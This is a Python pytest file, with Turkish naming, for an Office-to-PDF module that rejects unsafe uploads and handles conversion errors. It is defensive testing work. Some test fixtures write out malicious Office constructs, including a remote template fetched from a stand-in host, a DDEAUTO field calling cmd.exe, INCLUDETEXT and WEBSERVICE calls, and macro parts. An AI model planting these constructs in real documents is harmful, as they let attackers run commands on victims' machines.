"""moduller/cyan-pdf Office -> PDF doğrulama ve hata yönetimi testleri."""

import importlib.util
import io
import os
import subprocess
import sys
import types
import zipfile
from pathlib import Path
from unittest.mock import MagicMock

import pytest

ROOT_DIR = Path(__file__).resolve().parents[1]
MODULE_PATH = ROOT_DIR / "moduller" / "cyan-pdf" / "__init__.py"


def _has_spec(name):
    """Üst paket yoksa hata fırlatmadan modül varlığını kontrol eder."""
    try:
        return importlib.util.find_spec(name) is not None
    except ModuleNotFoundError:
        return False


def _load_cyan_pdf():
    """moduller/cyan-pdf/__init__.py modülünü importlib ile güvenli şekilde yükler."""
    if str(ROOT_DIR) not in sys.path:
        sys.path.insert(0, str(ROOT_DIR))

    # Test ortamında isteğe bağlı bağımlılıklar yoksa hafif sahte modüller sağla
    if not _has_spec("aiohttp") and "aiohttp" not in sys.modules:
        aiohttp_stub = types.ModuleType("aiohttp")
        aiohttp_stub.web = types.SimpleNamespace(json_response=lambda data: data)
        sys.modules["aiohttp"] = aiohttp_stub

    if not _has_spec("desktop.downloader") and "desktop.downloader" not in sys.modules:
        desktop_pkg = sys.modules.setdefault("desktop", types.ModuleType("desktop"))
        downloader_stub = types.ModuleType("desktop.downloader")
        downloader_stub.windows_downloads_dir = lambda: str(ROOT_DIR)
        downloader_stub.open_in_explorer = lambda _path: None
        desktop_pkg.downloader = downloader_stub
        sys.modules["desktop.downloader"] = downloader_stub

    spec = importlib.util.spec_from_file_location("cyan_pdf_module", MODULE_PATH)
    assert spec is not None and spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


cyan_pdf = _load_cyan_pdf()


def _make_ooxml(ext, *, extra_files=None, content_types=None, encrypt_entry=False):
    """Bellekte geçerli bir OOXML (ZIP) belge bayt dizisi üretir."""
    ct_value = cyan_pdf.OFFICE[ext]["ct"]
    ct_xml = content_types if content_types is not None else (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
        f'<Override PartName="/main.xml" ContentType="{ct_value}"/>'
        "</Types>"
    ).encode("utf-8")

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        if ct_xml is not False:
            zf.writestr("[Content_Types].xml", ct_xml)
        for part_name, payload in (extra_files or {}).items():
            zf.writestr(part_name, payload)

    raw = buf.getvalue()
    if encrypt_entry:
        data = bytearray(raw)
        eocd = data.rfind(b"PK\x05\x06")
        assert eocd != -1
        cd_offset = int.from_bytes(data[eocd + 16 : eocd + 20], "little")
        assert data[0:4] == b"PK\x03\x04"
        assert data[cd_offset : cd_offset + 4] == b"PK\x01\x02"
        data[6] |= 0x01
        data[cd_offset + 8] |= 0x01
        raw = bytes(data)
        with zipfile.ZipFile(io.BytesIO(raw), "r") as check_zf:
            infos = check_zf.infolist()
            assert infos and (infos[0].flag_bits & 0x1)
            assert raw[infos[0].header_offset + 6] & 0x1
    return raw


def _patch_windows_env(monkeypatch, *, popen=None):
    """Gerçek Office/PowerShell açmadan ve global os.name değiştirmeden Windows ortamını taklit eder."""
    orig_is_file = Path.is_file
    monkeypatch.setattr(cyan_pdf, "os", types.SimpleNamespace(name="nt", environ=os.environ))
    monkeypatch.setattr(
        Path,
        "is_file",
        lambda self: True if self.name.lower() == "powershell.exe" else orig_is_file(self),
    )

    class _DummyStartupInfo:
        dwFlags = 0
        wShowWindow = 0

    fake_subprocess = types.SimpleNamespace(
        STARTUPINFO=_DummyStartupInfo,
        STARTF_USESHOWWINDOW=1,
        CREATE_NO_WINDOW=0x08000000,
        DEVNULL=subprocess.DEVNULL,
        TimeoutExpired=subprocess.TimeoutExpired,
        Popen=popen if popen is not None else MagicMock(),
    )
    monkeypatch.setattr(cyan_pdf, "subprocess", fake_subprocess)
    return fake_subprocess.Popen


# --- Office tür doğrulama ----------------------------------------------------

@pytest.mark.parametrize(
    ("filename", "ext", "expected_kind"),
    [
        ("rapor.docx", ".docx", "word"),
        ("SUNUM.PPTX", ".pptx", "powerpoint"),
        ("tablo.xlsx", ".xlsx", "excel"),
    ],
)
def test_validate_office_gecerli_turler(filename, ext, expected_kind):
    raw = _make_ooxml(ext)
    info = cyan_pdf.validate_office(raw, filename)
    assert info["kind"] == expected_kind
    assert info == cyan_pdf.OFFICE[ext]


@pytest.mark.parametrize("filename", ["belge.doc", "sunum.ppt", "tablo.xls", "makro.docm", "not.pdf", "", None])
def test_validate_office_desteklenmeyen_uzanti(filename):
    with pytest.raises(ValueError, match=r"Yalnız \.docx, \.pptx veya \.xlsx"):
        cyan_pdf.validate_office(b"PK\x03\x04", filename)


def test_validate_office_uzanti_icerik_uyusmazligi():
    xlsx_bytes = _make_ooxml(".xlsx")
    with pytest.raises(ValueError, match="uyuşmuyor"):
        cyan_pdf.validate_office(xlsx_bytes, "yanlis.docx")


def test_validate_office_desteklenmeyen_sablon_icerik_turu():
    template_ct = (
        b'<Types><Override PartName="/word/document.xml" '
        b'ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.template.main+xml"/></Types>'
    )
    raw = _make_ooxml(".docx", content_types=template_ct)
    with pytest.raises(ValueError, match="uyuşmuyor"):
        cyan_pdf.validate_office(raw, "sablon.docx")


# --- Geçersiz dosya ve güvenlik testleri -------------------------------------

def test_validate_office_eski_ole_veya_parolali_imza():
    ole_raw = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 32
    with pytest.raises(ValueError, match="Parola korumalı veya eski biçimli"):
        cyan_pdf.validate_office(ole_raw, "eski.docx")


@pytest.mark.parametrize("raw", [b"", b"duz metin", b"%PDF-1.7\n"])
def test_validate_office_zip_olmayan_dosya(raw):
    with pytest.raises(ValueError, match="geçerli bir Word"):
        cyan_pdf.validate_office(raw, "bozuk.docx")


def test_validate_office_bozuk_zip_yapisi():
    with pytest.raises(ValueError, match="bozuk"):
        cyan_pdf.validate_office(b"PK\x03\x04bozuk-zip-verisi", "bozuk.pptx")


def test_validate_office_bos_zip():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w"):
        pass
    with pytest.raises(ValueError, match=r"Dosya geçerli bir Word \(\.docx\) belgesi değil"):
        cyan_pdf.validate_office(buf.getvalue(), "bos.docx")


def test_validate_office_sifreli_zip_girisi():
    raw = _make_ooxml(".docx", encrypt_entry=True)
    with pytest.raises(ValueError, match="Parola korumalı"):
        cyan_pdf.validate_office(raw, "sifreli.docx")


def test_validate_office_content_types_eksik():
    raw = _make_ooxml(".docx", content_types=False, extra_files={"word/document.xml": b"<w:document/>"})
    with pytest.raises(ValueError, match="geçerli bir Word"):
        cyan_pdf.validate_office(raw, "eksik.docx")


def test_validate_office_dis_baglanti_engellenir_hyperlink_izinli():
    safe_rels = (
        b'<Relationships>'
        b'<Relationship Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" '
        b'Target="https://example.com" TargetMode="External"/>'
        b'</Relationships>'
    )
    ok_raw = _make_ooxml(".docx", extra_files={"word/_rels/document.xml.rels": safe_rels})
    assert cyan_pdf.validate_office(ok_raw, "linkli.docx")["kind"] == "word"

    bad_rels = (
        b'<Relationships>'
        b'<Relationship Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
        b'Target="http://evil.invalid/t.dotm" TargetMode="External"/>'
        b'</Relationships>'
    )
    bad_raw = _make_ooxml(".docx", extra_files={"word/_rels/document.xml.rels": bad_rels})
    with pytest.raises(ValueError, match="dış kaynaklara bağlantı"):
        cyan_pdf.validate_office(bad_raw, "sablonlu.docx")


@pytest.mark.parametrize(
    "doc_xml",
    [
        b'<w:document><w:fldSimple w:instr=" INCLUDETEXT \\"http://example.com\\" "/></w:document>',
        (
            b'<w:document>'
            b'<w:fldChar w:fldCharType="begin"/>'
            b'<w:instrText> DDEAUTO </w:instrText>'
            b'<w:instrText>c:\\\\windows\\\\system32\\\\cmd.exe</w:instrText>'
            b'<w:fldChar w:fldCharType="end"/>'
            b'</w:document>'
        ),
    ],
)
def test_validate_office_word_tehlikeli_alanlar(doc_xml):
    raw = _make_ooxml(".docx", extra_files={"word/document.xml": doc_xml})
    with pytest.raises(ValueError, match="dış kaynaklara bağlantı"):
        cyan_pdf.validate_office(raw, "alan.docx")


def test_validate_office_excel_dis_yenileme_ve_tehlikeli_formul():
    conn_raw = _make_ooxml(
        ".xlsx",
        extra_files={"xl/connections.xml": b'<connections><connection refreshOnLoad="1"/></connections>'},
    )
    with pytest.raises(ValueError, match="dış veriyi yenileyen"):
        cyan_pdf.validate_office(conn_raw, "baglanti.xlsx")

    formula_raw = _make_ooxml(
        ".xlsx",
        extra_files={"xl/worksheets/sheet1.xml": b'<worksheet><f>_xlfn.WEBSERVICE("http://x")</f></worksheet>'},
    )
    with pytest.raises(ValueError, match="internetten veri çeken formüller"):
        cyan_pdf.validate_office(formula_raw, "formul.xlsx")


# --- Makro ve ActiveX testleri -----------------------------------------------

@pytest.mark.parametrize(
    ("ext", "macro_part"),
    [
        (".docx", "word/vbaProject.bin"),
        (".docx", "word/vbaData.xml"),
        (".docx", "word/activeX/activeX1.xml"),
        (".xlsx", "xl/macrosheets/sheet1.xml"),
        (".xlsx", "xl/intlMacrosheets/sheet1.xml"),
    ],
)
def test_validate_office_makro_ve_activex_dosyalari(ext, macro_part):
    raw = _make_ooxml(ext, extra_files={macro_part: b"dummy"})
    with pytest.raises(ValueError, match="Makro veya ActiveX"):
        cyan_pdf.validate_office(raw, f"makrolu{ext}")


@pytest.mark.parametrize("marker", [b"macroEnabled", b"vbaProject", b"macrosheet", b"activeX"])
def test_validate_office_content_types_makro_belirteci(marker):
    ct = (
        b'<Types>'
        b'<Override PartName="/word/document.xml" '
        b'ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>'
        b'<Override PartName="/x" ContentType="application/' + marker + b'"/>'
        b'</Types>'
    )
    raw = _make_ooxml(".docx", content_types=ct)
    with pytest.raises(ValueError, match="Makro veya ActiveX"):
        cyan_pdf.validate_office(raw, "makro_ct.docx")


# --- Dönüştürme ve PDF hata testleri (gerçek Office açmadan) -----------------

def test_convert_office_windows_disi_hata(monkeypatch):
    monkeypatch.setattr(cyan_pdf, "os", types.SimpleNamespace(name="posix", environ=os.environ))
    with pytest.raises(ValueError, match="yalnız Windows"):
        cyan_pdf.convert_office(_make_ooxml(".docx"), "rapor.docx")


def test_convert_office_powershell_eksik(monkeypatch):
    orig_is_file = Path.is_file
    monkeypatch.setattr(cyan_pdf, "os", types.SimpleNamespace(name="nt", environ=os.environ))
    monkeypatch.setattr(
        Path,
        "is_file",
        lambda self: False if self.name.lower() == "powershell.exe" else orig_is_file(self),
    )
    with pytest.raises(ValueError, match="PowerShell bulunamadı"):
        cyan_pdf.convert_office(_make_ooxml(".docx"), "rapor.docx")


@pytest.mark.parametrize(
    ("ext", "exit_code", "expected_text"),
    [
        (".docx", 10, "başlatılamadı"),
        (".pptx", 11, "şu anda açık"),
        (".docx", 12, "açılamadı"),
        (".xlsx", 13, "yazdırma alanını"),
        (".docx", 99, "tamamlanamadı"),
    ],
)
def test_convert_office_cikis_kodlari(monkeypatch, ext, exit_code, expected_text):
    fake_proc = MagicMock()
    fake_proc.wait.return_value = exit_code
    popen_mock = _patch_windows_env(monkeypatch, popen=MagicMock(return_value=fake_proc))

    with pytest.raises(ValueError, match=expected_text):
        cyan_pdf.convert_office(_make_ooxml(ext), f"dosya{ext}")

    assert popen_mock.call_count == 1


def test_convert_office_zaman_asimi(monkeypatch):
    assert not hasattr(cyan_pdf, "_kill_owned")
    assert not hasattr(cyan_pdf, "_filetime_now")

    fake_proc = MagicMock()
    fake_proc.wait.side_effect = [subprocess.TimeoutExpired(cmd="ps", timeout=1), 0]
    popen_mock = _patch_windows_env(monkeypatch, popen=MagicMock(return_value=fake_proc))

    with pytest.raises(ValueError, match=r"yanıt vermedi.*kapatılmadı"):
        cyan_pdf.convert_office(_make_ooxml(".docx"), "yavas.docx")

    assert popen_mock.call_count == 1
    fake_proc.kill.assert_called_once()
    assert fake_proc.wait.call_count == 2


def test_convert_office_pdf_olusturulamadi(monkeypatch):
    fake_proc = MagicMock()
    fake_proc.wait.return_value = 0
    _patch_windows_env(monkeypatch, popen=MagicMock(return_value=fake_proc))

    with pytest.raises(ValueError, match="PDF dosyasını oluşturamadı"):
        cyan_pdf.convert_office(_make_ooxml(".docx"), "eksik_cikti.docx")


def test_convert_office_basarili_mock_donusum(monkeypatch):
    pdf_bytes = b"%PDF-1.4\nfake-content"
    captured_tmp = {}

    def _fake_popen(_cmd, **kwargs):
        out_path = Path(kwargs["env"]["CYAN_PDF_OUT"])
        captured_tmp["dir"] = out_path.parent
        out_path.write_bytes(pdf_bytes)
        proc = MagicMock()
        proc.wait.return_value = 0
        return proc

    _patch_windows_env(monkeypatch, popen=_fake_popen)
    monkeypatch.setattr(cyan_pdf, "_check_pdf", lambda data: None)

    result = cyan_pdf.convert_office(_make_ooxml(".docx"), "tamam.docx")
    assert result == pdf_bytes
    assert not captured_tmp["dir"].exists()


def test_check_pdf_hatali_baslik_bos_ve_sayfa_limiti(monkeypatch):
    with pytest.raises(ValueError, match="geçerli bir PDF üretmedi"):
        cyan_pdf._check_pdf(b"NOTPDF")

    def _install_fake_pypdf(page_count):
        fake_pypdf = types.ModuleType("pypdf")
        fake_pypdf.PdfReader = lambda _stream: types.SimpleNamespace(pages=[object()] * page_count)
        monkeypatch.setitem(sys.modules, "pypdf", fake_pypdf)

    _install_fake_pypdf(0)
    with pytest.raises(ValueError, match="Oluşan PDF boş"):
        cyan_pdf._check_pdf(b"%PDF-1.7\n")

    _install_fake_pypdf(501)
    with pytest.raises(ValueError, match="En fazla 500 sayfa"):
        cyan_pdf._check_pdf(b"%PDF-1.7\n")
